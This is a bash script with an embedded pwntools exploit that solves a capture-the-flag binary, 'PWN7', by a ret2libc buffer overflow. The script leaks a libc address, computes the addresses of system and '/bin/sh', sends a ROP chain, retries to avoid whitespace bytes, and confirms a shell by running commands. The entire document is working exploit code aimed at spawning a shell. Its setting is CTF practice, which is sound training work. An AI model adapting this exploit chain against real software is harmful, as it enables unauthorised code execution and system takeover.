#!/usr/bin/env bash
# PWN7 local verification — ret2libc (verified on Kali glibc 2.43)
cd /home/kali/ctf/PWN7
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='info')

POP_RDI = 0x400e23   # pop rdi ; ret (binary, PIE off)
OFFSET  = 0x118      # buf(rbp-0x110) -> saved rip(rbp+8)

# local Kali glibc 2.43 offsets (verified)
MALLOC_OFF = 0xa4f70
SYSTEM_OFF = 0x543f0
BINSH_OFF  = 0x1ab192
RET_OFF    = 0x28676   # single ret gadget (stack alignment for system movaps)

WHITESPACE = b' \t\n\x0b\x0c\r'

for attempt in range(1, 60):
    io = process('./pwn')
    io.recvuntil(b'your gift : ')
    leak = int(io.recvuntil(b'\n', drop=True), 16)
    base   = leak - MALLOC_OFF
    system = base + SYSTEM_OFF
    binsh  = base + BINSH_OFF
    ret    = base + RET_OFF
    payload = b'A'*OFFSET + p64(POP_RDI) + p64(binsh) + p64(ret) + p64(system)

    bad = [hex(b) for b in payload if b in WHITESPACE]
    if bad:
        log.warning('attempt %d: whitespace byte %s -> retry', attempt, bad)
        io.close()
        continue

    log.info('malloc=%#x base=%#x system=%#x binsh=%#x', leak, base, system, binsh)
    io.sendline(payload)
    io.sendline(b'echo PWNED_$((6*7))')
    data = io.recvrepeat(2)
    if b'PWNED_42' in data:
        log.success('GOT SHELL: %s', data.strip())
        io.sendline(b'id')
        print(io.recvrepeat(1).decode(errors='replace'))
        io.close()
        break
    log.warning('attempt %d: no shell -> retry', attempt)
    io.close()
else:
    log.error('failed')
PYEOF
